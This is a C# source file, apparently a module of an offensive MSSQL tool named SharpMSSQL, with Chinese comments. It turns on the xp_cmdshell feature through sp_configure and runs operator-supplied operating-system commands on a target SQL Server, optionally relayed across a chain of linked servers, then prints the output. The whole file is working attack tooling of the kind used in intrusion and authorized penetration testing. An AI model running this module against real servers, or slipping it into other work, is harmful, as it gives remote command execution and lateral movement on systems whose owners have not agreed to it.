using System;

namespace SharpMSSQL.Modules
{
    /// <summary>
    /// 17.2.2 — xp_cmdshell
    ///
    /// enable/disable 透過 sp_configure (走 chain 的 EXEC AT)
    /// 執行 → xp_cmdshell '...' 的 stdout 走 chain 的 EXEC AT reader
    /// </summary>
    public static class XpCmdShellModule
    {
        public static void Run(SqlSession s, string arg)
        {
            if (string.IsNullOrWhiteSpace(arg))
            {
                s.Sink.Error("Usage: -M xp_cmdshell [enable|disable|<cmd>]");
                return;
            }

            string sub = arg.Trim();

            if (sub.Equals("enable", StringComparison.OrdinalIgnoreCase))
            {
                EnableFeature(s, true);
                s.Sink.Info("[+] xp_cmdshell enabled on " + Target(s));
            }
            else if (sub.Equals("disable", StringComparison.OrdinalIgnoreCase))
            {
                EnableFeature(s, false);
                s.Sink.Info("[+] xp_cmdshell disabled on " + Target(s));
            }
            else
            {
                string escaped = sub.Replace("'", "''");
                string inner = "EXEC xp_cmdshell '" + escaped + "';";

                s.Sink.Info("[*] Executing: " + s.WrapExec(inner));
                s.Sink.Info("[*] Target: " + Target(s));
                s.Sink.Info("---- stdout ----");

                try
                {
                    s.ExecReaderChainedToSink(inner);
                }
                catch (Exception e)
                {
                    s.Sink.Error("Execute failed: " + e.Message);
                    s.Sink.Error("    xp_cmdshell may be disabled → try '-M xp_cmdshell enable' first");
                }
            }
        }

        public static void EnableFeature(SqlSession s, bool on)
        {
            int val = on ? 1 : 0;
            s.ExecChained("EXEC sp_configure 'show advanced options', 1; RECONFIGURE;");
            s.ExecChained("EXEC sp_configure 'xp_cmdshell', " + val + "; RECONFIGURE;");
        }

        static string Target(SqlSession s)
        {
            return s.HasChain ? s.ChainHops[s.ChainHops.Count - 1] : s.Server;
        }
    }
}
